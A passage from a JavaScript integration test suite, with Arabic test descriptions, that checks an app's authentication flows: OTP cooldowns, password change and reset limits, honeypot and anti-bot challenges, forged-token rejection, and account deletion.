        `s1=${sw1.res.status}, s2=${sw2.res.status}, s3=${sw3.res.status}`);
    
      // 4.24 Sequential pending requests clear old target lock + unauthorized x-skip-otp-cooldown rejected (429)
      const pndU = await registerApiUser(base, { displayName: 'PendClr', username: `pnd_${runId}`, email: `pnd0_${runId}@gmail.com`, password: 'Pnd#StrongPassword1' });
      const pndT1 = `pnd_t1_${runId}@gmail.com`;
      const pndT2 = `pnd_t2_${runId}@gmail.com`;
      const pnd1 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: pndT1, password: 'Pnd#StrongPassword1' }, { Cookie: pndU.cookie });
      const pndUnauthSkip = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: pndT2, password: 'Pnd#StrongPassword1' }, { Cookie: pndU.cookie, 'x-skip-otp-cooldown': 'true' });
      const pnd2 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: pndT2, password: 'Pnd#StrongPassword1' }, skipCdHeaders(pndU.cookie));
      const pndT1NowFree = await registerApiUser(base, { displayName: 'GrabT1', username: `grabt1_${runId}`, email: pndT1, password: 'Grab#StrongPassword1' });
      record('4.24', 4,
        pnd1.status === 200 && pndUnauthSkip.status === 429 && pndUnauthSkip.json?.reason === 'COOLDOWN' && pnd2.status === 200 && pndT1NowFree.status === 201,
        'مسح حجز البريد المعلّق السابق عند طلب بريد جديد وتجاهل ترويسة تخطي المهلة بدون المفتاح السري',
        `p1=${pnd1.status}, unauthSkip=${pndUnauthSkip.status}, p2=${pnd2.status}, t1Free=${pndT1NowFree.status}`);
    
      // 4.25 Moving email A -> B removes it from A's previousEmails list
      const prevDisk = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'users.json'), 'utf8'));
      const swAOnDisk = prevDisk.find(u => u && u.id === swA.user.id);
      const swBOnDisk = prevDisk.find(u => u && u.id === swB.user.id);
      const swAPrevCleaned = Array.isArray(swAOnDisk?.previousEmails) && swAOnDisk.previousEmails.includes(swCEm) && !swAOnDisk.previousEmails.includes(swAEm);
      record('4.25', 4, swAPrevCleaned && swBOnDisk?.email === swAEm,
        'تطهير البريد المنتقل من قائمة previousEmails للحساب السابق عند امتلاكه من حساب آخر',
        `swAPrevCleaned=${swAPrevCleaned}, hasC=${Boolean(swAOnDisk?.previousEmails?.includes(swCEm))}, swBEmail=${swBOnDisk?.email}`);
    
      // 1.38/1.39/6.11 Cross-purpose global OTP cooldown sharing across verify -> reset (anti-email-bombing)
      const bombU = await registerApiUser(base, { displayName: 'Bomb Guard', username: `bomb_${runId}`, email: `bomb.guard.${runId}@gmail.com`, password: 'StrongPassword#123' });
      const bVer = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: bombU.cookie });
      await req(base, 'POST', '/api/auth/email/confirm-verify-otp', { otpCode: bVer.json?.devPreviewCode }, { Cookie: bombU.cookie });
      const bRstCd = await req(base, 'POST', '/api/auth/send-reset-otp', { email: `bombguard${runId}+alias@googlemail.com` });
      record('1.38/1.39/6.11-global-cd', 1, bVer.status === 200 && bRstCd.status === 429 && bRstCd.json?.reason === 'COOLDOWN',
        'مشاركة مهلة انتظار OTP عبر الأغراض ومرادفات Gmail لمنع إغراق البريد (global cooldown)',
        `verify=${bVer.status}, resetImmediate=${bRstCd.status}/${bRstCd.json?.reason}`);
    
      // =========================================================================
      // SECTION 5: Change Password, History (Last 3), Device Limits (3/24h, 1/48h), Reset OTP
      // =========================================================================
      const pwU = await registerApiUser(base, { displayName: 'Pw User', username: `pwu_${runId}`, email: `pwu_${runId}@gmail.com`, password: 'P1#StrongPassword' });
      const pwOther = await registerApiUser(base, { displayName: 'Pw Other', username: `pwo_${runId}`, email: `pwo_${runId}@gmail.com`, password: 'Other#StrongPass1' });
      const pwDev2 = await req(base, 'POST', '/api/auth/login', { identifier: pwU.user.username, password: 'P1#StrongPassword' }, { 'x-device-id': 'pw_other_dev' });
      const pwDev2Cookie = extractCookie(pwDev2.res, 'sc_session');
    
      const pwWrongOld = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'Bad', newPassword: 'P2#StrongPassword' }, { Cookie: pwU.cookie });
      const pwSame = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P1#StrongPassword', newPassword: 'P1#StrongPassword' }, { Cookie: pwU.cookie });
      const pwMismatch = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P1#StrongPassword', newPassword: 'P2#StrongPassword', confirmPassword: 'Diff#Password2' }, { Cookie: pwU.cookie });
      const pwHp = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P1#StrongPassword', newPassword: 'P2#StrongPassword', fax_number: 'bot' }, { Cookie: pwU.cookie });
      const pwCross = await req(base, 'POST', '/api/auth/change-password', { userId: pwOther.user.id, oldPassword: 'P1#StrongPassword', newPassword: 'P2#StrongPassword' }, { Cookie: pwU.cookie });
      record('5.1/5.2/5.10/5.11', 5,
        pwWrongOld.status === 401 && String(pwWrongOld.json?.message || '').includes('غير صحيحة') &&
        pwSame.status === 400 && String(pwSame.json?.message || '').includes('مطابقة') &&
        pwMismatch.status === 400 && String(pwMismatch.json?.message || '').includes('غير متطابقين') &&
        pwHp.status === 403 && pwHp.json?.isBot === true && pwCross.status === 403 && !pwCross.json?.isBot,
        'رفض كلمة السر القديمة الخاطئة/المطابقة/غير المتطابقة/Honeypot واستهداف حساب آخر',
        `wrong=${pwWrongOld.status}, same=${pwSame.status}, mismatch=${pwMismatch.status}, hp=${pwHp.status}/${pwHp.json?.isBot}, cross=${pwCross.status}/${Boolean(pwCross.json?.isBot)}`);
    
      // 5.4 / 5.7 / 5.23 Password strength rules on change-password, no bypass via POST /api/users, and reset-OTP honeypot
      const pwWeakRes = await Promise.all(['short1!', 'Password123', `My_pwu_${runId}#1`].map(np =>
        req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P1#StrongPassword', newPassword: np }, { Cookie: pwU.cookie })
      ));
      const pwBypassRes = await req(base, 'POST', '/api/users', { id: pwU.user.id, password: 'Bypass#Password9' }, { Cookie: pwU.cookie });
      const pwBypassFail = await req(base, 'POST', '/api/auth/login', { identifier: pwU.user.username, password: 'Bypass#Password9' });
      const rstHpSend = await req(base, 'POST', '/api/auth/send-reset-otp', { email: pwU.user.email, fax_number: 'bot' });
      const rstHpConfirm = await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: pwU.user.email, otpCode: '123456', newPassword: 'New#StrongPass9', hp_website: 'bot' });
      record('5.4/5.7/5.23', 5,
        pwWeakRes.every(r => r.status === 400) &&
        pwBypassRes.status === 403 && pwBypassRes.json?.error === 'USE_DEDICATED_AUTH_ROUTE' && pwBypassFail.status === 401 &&
        rstHpSend.status === 403 && rstHpSend.json?.isBot === true &&
        rstHpConfirm.status === 403 && rstHpConfirm.json?.isBot === true,
        'قوة كلمة السر في التغيير، منع تجاوز حد التغيير عبر POST /api/users، ومصائد Honeypot في إعادة التعيين',
        `weak=${pwWeakRes.map(r => r.status).join(',')}, bypass=${pwBypassRes.status}/${pwBypassRes.json?.error}/login=${pwBypassFail.status}, hp=${rstHpSend.status}/${rstHpSend.json?.isBot}:${rstHpConfirm.status}/${rstHpConfirm.json?.isBot}`);
    
      // 5.5 / 5.8 P1 -> P2 -> P3 (check P1 refused, other device revoked, current device rotated)
      const chg1 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P1#StrongPassword', newPassword: 'P2#StrongPassword' }, { Cookie: pwU.cookie });
      const rawCookie2 = extractCookie(chg1.res, 'sc_session');
      const cookie2 = rawCookie2 || pwU.cookie;
      const oldDevCheck = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: pwDev2Cookie });
      const reuseP1 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P2#StrongPassword', newPassword: 'P1#StrongPassword' }, { Cookie: cookie2 });
      const chg2 = await req(base, 'POST', '/api/auth/change-password-direct', { oldPassword: 'P2#StrongPassword', newPassword: 'P3#StrongPassword' }, { Cookie: cookie2 });
      const cookie3 = extractCookie(chg2.res, 'sc_session') || cookie2;
      const chg3 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P3#StrongPassword', newPassword: 'P4#StrongPassword' }, { Cookie: cookie3 });
      const cookie4 = extractCookie(chg3.res, 'sc_session') || cookie3;
      // 5.6 4th change within 24h from trusted device -> 429!
      const chg4Blocked = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'P4#StrongPassword', newPassword: 'P5#StrongPassword' }, { Cookie: cookie4 });
      // 5.31 Independence: another account CAN use P1!
      const otherCanUseP1 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'Other#StrongPass1', newPassword: 'P1#StrongPassword' }, { Cookie: pwOther.cookie });
      record('5.5/5.6-trusted/5.8/5.31', 5,
        chg1.status === 200 && chg1.json?.sessionsRotated === true && Boolean(rawCookie2) && rawCookie2 !== pwU.cookie && oldDevCheck.status === 401 &&
        reuseP1.status === 400 && reuseP1.json?.passwordReused === true &&
        chg2.status === 200 && chg3.status === 200 &&
        chg4Blocked.status === 429 && chg4Blocked.json?.rateLimitExceeded === true &&
        otherCanUseP1.status === 200,
        'تاريخ آخر 3 كلمات سر، تدوير الجلسات، حد 3 تغييرات/24 ساعة للجهاز الموثوق، واستقلال التاريخ بين الحسابات',
        `c1=${chg1.status}/rot=${Boolean(rawCookie2) && rawCookie2 !== pwU.cookie}, oldDev=${oldDevCheck.status}, reuse=${reuseP1.status}, c2=${chg2.status}, c3=${chg3.status}, c4=${chg4Blocked.status}/${chg4Blocked.json?.rateLimitExceeded}, other=${otherCanUseP1.status}`);
    
      // 5.6 New device limit (1 change / 48h)
      const ndU = await registerApiUser(base, { displayName: 'ND User', username: `ndu_${runId}`, email: `ndu_${runId}@gmail.com`, password: 'Nd1#StrongPassword' });
      const ndLogin = await req(base, 'POST', '/api/auth/login', { identifier: ndU.user.username, password: 'Nd1#StrongPassword' }, { 'X-Forwarded-For': '192.0.2.55', 'User-Agent': 'NewBrowser/2.0' });
      const ndCookie = extractCookie(ndLogin.res, 'sc_session');
      const ndChg1 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'Nd1#StrongPassword', newPassword: 'Nd2#StrongPassword' }, { Cookie: ndCookie, 'X-Forwarded-For': '192.0.2.55', 'User-Agent': 'NewBrowser/2.0' });
      const rawNdCookie2 = extractCookie(ndChg1.res, 'sc_session');
      const ndRotated = Boolean(rawNdCookie2) && rawNdCookie2 !== ndCookie;
      const ndChg2 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'Nd2#StrongPassword', newPassword: 'Nd3#StrongPassword' }, { Cookie: rawNdCookie2, 'X-Forwarded-For': '192.0.2.55', 'User-Agent': 'NewBrowser/2.0' });
      record('5.6/5.29-newdev', 5,
        ndChg1.status === 200 && ndRotated && ndChg2.status === 429 && ndChg2.json?.newDevicePasswordLimitExceeded === true,
        'حد تغيير واحد/48 ساعة من جهاز أو شبكة IP جديدة (newDevicePasswordLimitExceeded) مع تدوير الجلسة',
        `nd1=${ndChg1.status}/rot=${ndRotated}, nd2=${ndChg2.status}/${ndChg2.json?.newDevicePasswordLimitExceeded}`);
    
      // 5.13 / 5.14 / 5.15 / 5.18 Reset password with OTP + Gmail alias + works with revoked cookie
      const rstU = await registerVerifiedApiUser(base, { displayName: 'Reset U', username: `rst_${runId}`, email: `rst.user.${runId}@gmail.com`, password: 'Rst1#StrongPassword' });
      await req(base, 'POST', '/api/auth/logout', {}, { Cookie: rstU.cookie }); // now cookie is revoked!
    
      const rstBad = await req(base, 'POST', '/api/auth/send-reset-otp', { email: 'just_username' });
      const rstEnum = await req(base, 'POST', '/api/auth/send-reset-otp', { email: `missing_${runId}@gmail.com` });
      const rstSend = await req(base, 'POST', '/api/auth/send-reset-otp', { email: `rstuser${runId}+r@googlemail.com` }, { Cookie: rstU.cookie });
      const rstCrossId = await req(base, 'POST', '/auth/reset-password-with-otp', {
        email: `rstuser${runId}@gmail.com`,
        userId: gBase.user.id,
        otpCode: rstSend.json?.devPreviewCode,
        newPassword: 'Rst2#StrongPassword'
      });
      const rstDone = await req(base, 'POST', '/auth/reset-password-with-otp', {
        email: `rstuser${runId}@gmail.com`,
        otpCode: rstSend.json?.devPreviewCode,
        newPassword: 'Rst2#StrongPassword'
      }, { Cookie: rstU.cookie });
      const rstOldFail = await req(base, 'POST', '/api/auth/login', { identifier: rstU.user.email, password: 'Rst1#StrongPassword' });
      const rstNewOk = await req(base, 'POST', '/api/auth/login', { identifier: rstU.user.email, password: 'Rst2#StrongPassword' });
      const legacyConfirm = await req(base, 'POST', '/api/auth/confirm-reset-password', { email: rstU.user.email, newPassword: 'Rst3#StrongPassword' });
      // 5.30 Exhaust 5 wrong OTPs on reset-password-with-otp
      const rstExU = await registerVerifiedApiUser(base, { displayName: 'RstEx', username: `rstex_${runId}`, email: `rstex_${runId}@gmail.com`, password: 'RstEx1#StrongPassword' });
      const rstExSend = await req(base, 'POST', '/api/auth/send-reset-otp', { email: rstExU.user.email });
      const rstExAttempts = [];
      for (let i = 0; i < 5; i++) {
        rstExAttempts.push(await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: rstExU.user.email, otpCode: '000000', newPassword: 'RstEx2#StrongPassword' }));
      }
      const rstEx5 = rstExAttempts[4];
      const rstExRealAfter = await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: rstExU.user.email, otpCode: rstExSend.json?.devPreviewCode, newPassword: 'RstEx2#StrongPassword' });
      record('5.13-5.16/5.18/5.30', 5,
        rstBad.status === 400 && rstEnum.status === 200 && rstEnum.json?.emailSent === true && !rstEnum.json?.devPreviewCode &&
        rstSend.status === 200 && rstCrossId.status === 403 && !rstCrossId.json?.isBot && rstDone.status === 200 && rstOldFail.status === 401 && rstNewOk.status === 200 &&
        legacyConfirm.status === 401 && legacyConfirm.json?.sessionRevoked === true &&
        rstExAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidOtp === true) &&
        rstEx5?.status === 400 && rstEx5?.json?.otpExhausted === true &&
        rstExRealAfter.status === 429 && rstExRealAfter.json?.otpLocked === true && rstExRealAfter.json?.rateLimitExceeded === true,
        'إعادة تعيين كلمة السر بـ OTP (Gmail alias، منع تعداد، منع تعارض المعرّفات، استنفاد 5 أخطاء وقفل التحقق 429 otpLocked، وتعطيل المسار القديم)',
        `bad=${rstBad.status}, enum=${rstEnum.status}, cross=${rstCrossId.status}/bot=${Boolean(rstCrossId.json?.isBot)}, done=${rstDone.status}, ex1..5=${rstExAttempts.map(r => `${r.status}/${r.json?.invalidOtp ?? r.json?.otpExhausted}`).join(',')}, exAfter=${rstExRealAfter.status}/${rstExRealAfter.json?.otpLocked}, leg=${legacyConfirm.status}/${legacyConfirm.json?.sessionRevoked}`);
    
      // 5.20 Reset OTP enforces password strength & last-3 history (oldest P1 rejected) WITHOUT burning the OTP
      const rhU = await registerVerifiedApiUser(base, { displayName: 'ResetHist', username: `rsth_${runId}`, email: `rsth_${runId}@gmail.com`, password: 'RstH1#StrongPassword' });
      const rhChg1 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'RstH1#StrongPassword', newPassword: 'RstH2#StrongPassword' }, { Cookie: rhU.cookie });
      const rhCookie2 = extractCookie(rhChg1.res, 'sc_session') || rhU.cookie;
      const rhChg2 = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'RstH2#StrongPassword', newPassword: 'RstH3#StrongPassword' }, { Cookie: rhCookie2 });
      const rhSend = await req(base, 'POST', '/api/auth/send-reset-otp', { email: rhU.user.email });
      const rhWeak = await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: rhU.user.email, otpCode: rhSend.json?.devPreviewCode, newPassword: 'weak' });
      const rhReuseOldest = await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: rhU.user.email, otpCode: rhSend.json?.devPreviewCode, newPassword: 'RstH1#StrongPassword' });
      const rhValid = await req(base, 'POST', '/api/auth/reset-password-with-otp', { email: rhU.user.email, otpCode: rhSend.json?.devPreviewCode, newPassword: 'RstH4#StrongPassword' });
      record('5.20', 5,
        rhChg1.status === 200 && rhChg2.status === 200 &&
        rhWeak.status === 400 && !rhWeak.json?.passwordReused && !rhWeak.json?.otpExpired && !rhWeak.json?.otpMissing &&
        rhReuseOldest.status === 400 && rhReuseOldest.json?.passwordReused === true && rhValid.status === 200,
        'تطبيق قواعد القوة وتاريخ آخر 3 كلمات سر في إعادة التعيين دون استهلاك OTP عند الرفض',
        `chg=${rhChg1.status}/${rhChg2.status}, weak=${rhWeak.status}/${Boolean(rhWeak.json?.passwordReused)}, reuseP1=${rhReuseOldest.status}/${rhReuseOldest.json?.passwordReused}, validAfter=${rhValid.status}`);
    
      // 1.70 Duplicate displayName allowed & failed register-verify OTP does NOT appear in server logs
      const logInit = await req(base, 'POST', '/api/auth/register-init', {
        displayName: 'Shared Name',
        username: `logchk_${runId}`,
        email: `logchk_${runId}@gmail.com`,
        password: 'StrongPassword#123'
      }, { 'x-live-test-secret': TEST_SECRET });
      const logRealOtp = String(logInit.json?.devPreviewCode || '');
      const logWrongOtp = logRealOtp === '918273' ? '918274' : '918273';
      const logFailRes = await req(base, 'POST', '/api/auth/register-verify', { email: `logchk_${runId}@gmail.com`, otpCode: logWrongOtp });
      const dupDn2 = await registerApiUser(base, { displayName: 'Shared Name', username: `logdn2_${runId}`, email: `logdn2_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const dupDn3 = await registerApiUser(base, { displayName: 'Shared Name', username: `logdn3_${runId}`, email: `logdn3_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const srvLogs = String(getLogs() || '');
      const otpLeakedInLogs = (logRealOtp.length === 6 && srvLogs.includes(logRealOtp)) || srvLogs.includes(logWrongOtp);
      record('1.70', 1,
        logInit.status === 200 && logRealOtp.length === 6 &&
        dupDn2.status === 201 && dupDn3.status === 201 && logFailRes.status === 401 && logFailRes.json?.invalidOtp === true && !otpLeakedInLogs,
        'السماح بمشاركة الاسم الظاهر بين حسابات مختلفة وعدم تسريب رمز OTP الفاشل أو الحقيقي في سجلات الخادم',
        `init=${logInit.status}, otpLen=${logRealOtp.length}, dup=${dupDn2.status}/${dupDn3.status}, fail=${logFailRes.status}/${logFailRes.json?.invalidOtp}, leakedInLogs=${otpLeakedInLogs}`);
    
      // 1.65 Zero-Zombie check-availability after user deletion
      const zzEmail = `zzavail_${runId}@gmail.com`;
      const zzU = await registerApiUser(base, { displayName: 'ZZ Avail', username: `zzav_${runId}`, email: zzEmail, password: 'ZzAv#StrongPass1' });
      const zzDel = await req(base, 'POST', '/api/auth/delete-account', { userId: zzU.user.id, password: 'ZzAv#StrongPass1' }, { Cookie: zzU.cookie });
      const zzHs = await req(base, 'POST', '/api/auth/handshake', {}, { 'X-Forwarded-For': '198.51.100.165' });
      const zzAvail = await req(base, 'GET', `/api/auth/check-availability?email=${encodeURIComponent(zzEmail)}`, undefined, { 'x-handshake-token': zzHs.json?.handshakeToken || '', 'X-Forwarded-For': '198.51.100.165' });
      record('1.65', 1,
        zzDel.status === 200 && zzAvail.status === 200 && zzAvail.json?.available === true && zzAvail.json?.emailTaken === false,
        'تحرير البريد الإلكتروني فوراً في فحص التوفر بعد حذف الحساب (Zero-Zombie)',
        `del=${zzDel.status}, status=${zzAvail.status}, available=${zzAvail.json?.available}, emailTaken=${zzAvail.json?.emailTaken}`);
    
      // =========================================================================
      // SECTION 6: Anti-Bot SVG Challenge & Verify
      // =========================================================================
      const bc1 = await req(base, 'GET', '/api/auth/bot-challenge');
      const bc2 = await req(base, 'GET', '/api/auth/bot-challenge');
      const svg1 = String(bc1.json?.svg || '');
      const svg2 = String(bc2.json?.svg || '');
      const botFast = await req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: bc1.json?.challengeId, answer: '10', telemetry: { elapsedMs: 100 } });
      const botNoTel = await req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: bc2.json?.challengeId, answer: '10' });
      const botMissing = await req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: 'nonexistent', answer: '10', telemetry: { elapsedMs: 1000 } });
      record('6.1/6.3/6.7', 6,
        svg1.includes('<path') && !/<text/i.test(svg1) && svg1 !== svg2 &&
        botFast.status === 403 && botFast.json?.isBot === true && String(botFast.json?.message || '').includes('سريعة') &&
        botNoTel.status === 403 && botNoTel.json?.isBot === true && String(botNoTel.json?.message || '').includes('سريعة') &&
        botMissing.status === 403 && botMissing.json?.isBot === true && String(botMissing.json?.message || '').includes('غير صالح'),
        'تحدي SVG فريد بمسارات <path> فقط وحظر الاستجابة السريعة/نقص telemetry/المعرّف الوهمي',
        `unique=${svg1 !== svg2}, fast=${botFast.status}/${botFast.json?.isBot}/${String(botFast.json?.message || '').includes('سريعة')}, noTel=${botNoTel.status}/${botNoTel.json?.isBot}/${String(botNoTel.json?.message || '').includes('سريعة')}, missing=${botMissing.status}/${botMissing.json?.isBot}/${String(botMissing.json?.message || '').includes('غير صالح')}`);
    
      // 6.4 Reject forged client-generated hcaptcha_* and invalid sc_bt_* tokens
      const capTok = `hcaptcha_${Date.now()}_full${runId}`;
      const c1 = await req(base, 'POST', '/api/security/verify-captcha', { token: capTok });
      const c2 = await req(base, 'POST', '/api/security/verify-captcha', { token: 'sc_bt_forged_xyz' });
      const cForged = await req(base, 'POST', '/api/security/verify-captcha', { token: 'hcaptcha_forged_xyz' });
      record('6.4', 6,
        c1.status === 403 && c1.json?.isBot === true && c1.json?.invalidBotToken === true &&
        c2.status === 403 && c2.json?.isBot === true && c2.json?.invalidBotToken === true &&
        cForged.status === 403 && cForged.json?.isBot === true && cForged.json?.invalidBotToken === true,
        'رفض جميع رموز التحقق المصنّعة محلياً (hcaptcha_*) والرموز المزوّرة (sc_bt_*)',
        `${c1.status}/${c1.json?.invalidBotToken},${c2.status}/${c2.json?.invalidBotToken},${cForged.status}/${cForged.json?.invalidBotToken}`);
    
      // 6.3-rl bot-challenge 20/min IP rate limit & 6.8 verify-bot-challenge 8-fail IP lockout
      const bcRlIp = { 'X-Forwarded-For': '198.51.100.77' };
      const bcStatuses = [];
      let bc21RateLimited = false;
      for (let i = 0; i < 21; i++) {
        const r = await req(base, 'GET', '/api/auth/bot-challenge', undefined, bcRlIp);
        bcStatuses.push(r.status);
        if (i === 20) bc21RateLimited = r.status === 429 && r.json?.rateLimitExceeded === true;
      }
      const bvIp = { 'X-Forwarded-For': '198.51.100.78' };
      const bvResponses = [];
      for (let i = 0; i < 9; i++) {
        bvResponses.push(await req(base, 'POST', '/api/auth/verify-bot-challenge', { challengeId: `fake_${i}`, answer: '1', telemetry: { elapsedMs: 1000 } }, bvIp));
      }
      const bvBoundaryOk = bvResponses.slice(0, 8).every(r => r.status === 403 && r.json?.isBot === true) && bvResponses[8].status === 429 && bvResponses[8].json?.rateLimitExceeded === true;
      record('6.3-rl/6.8', 6, bcStatuses.slice(0, 20).every(s => s === 200) && bc21RateLimited && bvBoundaryOk,
        'حد طلب تحديات SVG Anti-Bot (20/دقيقة لكل IP) وقفل فشل التحقق بعد 8 محاولات (429)',
        `20th=${bcStatuses[19]}, 21st=${bcStatuses[20]}/${bc21RateLimited}, bvStatuses=${bvResponses.map(r => r.status).join(',')}`);
    
      // 2.23 Legacy plaintext password auto-upgrade to scrypt$ on login
      const legId = `usr_${crypto.randomUUID()}`;
      const legUname = `legacy_${runId}`;
      const legEmail = `legacy_${runId}@gmail.com`;
      const legPw = 'Legacy#Pass2026';
      const usersNow = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'users.json'), 'utf8'));
      usersNow.push({
        id: legId,
        username: legUname,
        displayName: 'Legacy User',
        email: legEmail,
        password: legPw,
        joinedDate: '2026',
        isEmailVerified: false
      });
      fs.writeFileSync(path.join(DATA_DIR, 'users.json'), JSON.stringify(usersNow, null, 2), 'utf8');
      const legLogin = await req(base, 'POST', '/api/auth/login', { identifier: legUname, password: legPw });
      const usersAfter = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'users.json'), 'utf8'));
      const legAfter = usersAfter.find(u => u && u.id === legId);
      const legLoginAfter = await req(base, 'POST', '/api/auth/login', { identifier: legUname, password: legPw });
      record('2.23-legacy-upgrade', 2,
        legLogin.status === 200 && String(legAfter?.password || '').startsWith('scrypt$') && legLoginAfter.status === 200,
        'ترقية كلمة المرور النصية القديمة تلقائياً إلى scrypt$ عند أول تسجيل دخول ناجح والتحقق من صلاحية الهاش في دخول ثانٍ',
        `login1=${legLogin.status}, hashPrefix=${String(legAfter?.password || '').slice(0, 10)}, login2=${legLoginAfter.status}`);
    
      // =========================================================================
      // SECTION 7: Delete Account (Multi-Account Keyring, 2FA, Cross-OTP Lock, Zero-Zombie)
      // =========================================================================
      const da = await registerApiUser(base, { displayName: 'DelA', username: `dela_${runId}`, email: `dela_${runId}@gmail.com`, password: 'DelA#StrongPass1' });
      const db = await registerApiUser(base, { displayName: 'DelB', username: `delb_${runId}`, email: `delb_${runId}@gmail.com`, password: 'DelB#StrongPass1' }, { Cookie: da.keyring });
      const daRingCookie = mergeCookieHeaders(db.cookie, db.keyring);
      // 7.20/7.25 Delete non-active keyring account A while B stays logged in!
      const delAOk = await req(base, 'POST', '/api/auth/delete-account', { userId: da.user.id, password: 'DelA#StrongPass1' }, { Cookie: daRingCookie });
      const ringAfterDelA = extractCookie(delAOk.res, 'sc_keyring');
      const switchDelA = await req(base, 'POST', '/api/auth/switch-session', { userId: da.user.id }, { Cookie: ringAfterDelA });
      const switchKeepB = await req(base, 'POST', '/api/auth/switch-session', { userId: db.user.id }, { Cookie: ringAfterDelA });
      const aOldMe = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: da.cookie });
      const aLoginAfter = await req(base, 'POST', '/api/auth/login', { identifier: da.user.username, password: 'DelA#StrongPass1' });
      const bStillMe = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: db.cookie });
      record('7.20/7.25', 7,
        delAOk.status === 200 && delAOk.json?.deletedNonActiveKeyringAccount === true && delAOk.json?.forceLogout === false &&
        Boolean(ringAfterDelA) && switchDelA.status === 401 && switchKeepB.status === 200 &&
        aOldMe.status === 401 && aLoginAfter.status === 401 && bStillMe.status === 200,
        'حذف حساب ثانوي من حلقة الحسابات وإبطال جلسته نهائياً مع بقاء الحساب النشط مسجل الدخول',
        `delA=${delAOk.status}/${delAOk.json?.deletedNonActiveKeyringAccount}/${delAOk.json?.forceLogout}, ringSw=${switchDelA.status}/${switchKeepB.status}, A=${aOldMe.status}/${aLoginAfter.status}, B=${bStillMe.status}`);
    
      // 7.17 Unauthorized delete-all-accounts outside prod -> 403
      const wipeUnauth = await req(base, 'POST', '/api/auth/delete-all-accounts', {});
      record('7.17-dev', 7, wipeUnauth.status === 403 && !wipeUnauth.json?.isBot,
        'حجب مسار المسح الجماعي خارج الإنتاج بدون تفويض (403)', `HTTP ${wipeUnauth.status}/bot=${Boolean(wipeUnauth.json?.isBot)}`);
    
      // 7.1-7.15 Full Delete Account Matrix (preflight, mismatch, otpRequired, otpMissing, 2FA, wrong pwd throttle across IPs, Zero-Zombie)
      const dm = await registerVerifiedApiUser(base, { displayName: 'DelMatrix', username: `delm_${runId}`, email: `delm_${runId}@gmail.com`, password: 'DelM#StrongPass1' });
      const dmPre = await req(base, 'POST', '/api/auth/delete-account/preflight', { userId: dm.user.id });
      const dmMismatch = await req(base, 'POST', '/api/auth/delete-account/preflight', { userId: dm.user.id, username: db.user.username });
      const dmNoOtp = await req(base, 'POST', '/api/auth/delete-account', { userId: dm.user.id, password: 'DelM#StrongPass1' });
      const dmMissingOtp = await req(base, 'POST', '/api/auth/delete-account', { userId: dm.user.id, password: 'DelM#StrongPass1', otpCode: '123456' });
      // Request OTP and delete verified account with wrong OTP x1 then real OTP (Zero-Zombie!)
      const dmOtpReq = await req(base, 'POST', '/api/auth/delete-account/request-otp', { userId: dm.user.id, password: 'DelM#StrongPass1' });
      const dmWrongOtp = await req(base, 'POST', '/api/auth/delete-account', { userId: dm.user.id, password: 'DelM#StrongPass1', otpCode: '000000' });
      const dmRace = await Promise.all([
        req(base, 'POST', '/api/auth/delete-account', { userId: dm.user.id, password: 'DelM#StrongPass1', otpCode: dmOtpReq.json?.devPreviewCode }),
        req(base, 'POST', '/api/auth/delete-account', { userId: dm.user.id, password: 'DelM#StrongPass1', otpCode: dmOtpReq.json?.devPreviewCode })
      ]);
      const dmLoginDeleted = await req(base, 'POST', '/api/auth/login', { identifier: dm.user.username, password: 'DelM#StrongPass1' });
      const dmMeDeleted = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: dm.cookie });
      const dmReReg = await registerApiUser(base, { displayName: 'DelMatrixNew', username: dm.user.username, email: dm.user.email, password: 'DelM#StrongPass2' });
      record('7.1-7.15', 7,
        dmPre.status === 200 && dmPre.json?.requiresEmailOtp === true &&
        dmMismatch.status === 403 && dmMismatch.json?.error === 'IDENTIFIER_MISMATCH' &&
        dmNoOtp.status === 400 && dmNoOtp.json?.otpRequired === true &&
        dmMissingOtp.status === 400 && dmMissingOtp.json?.otpMissing === true &&
        dmOtpReq.status === 200 && dmWrongOtp.status === 401 && dmWrongOtp.json?.invalidOtp === true &&
        dmRace.filter(r => r.status === 200).length === 1 &&
        dmRace.every(r => r.status === 200 || (r.status === 404 && r.json?.error === 'USER_NOT_FOUND') || (r.status === 409 && r.json?.inProgress === true)) &&
        dmLoginDeleted.status === 401 && dmMeDeleted.status === 401 &&
        dmReReg.status === 201 && dmReReg.user?.id !== dm.user.id,
        'مصفوفة حذف الحساب الكاملة (preflight، تعارض المعرّفات، otpRequired/Missing، منع التزامن، Zero-Zombie وإعادة التسجيل بمعرّف جديد)',
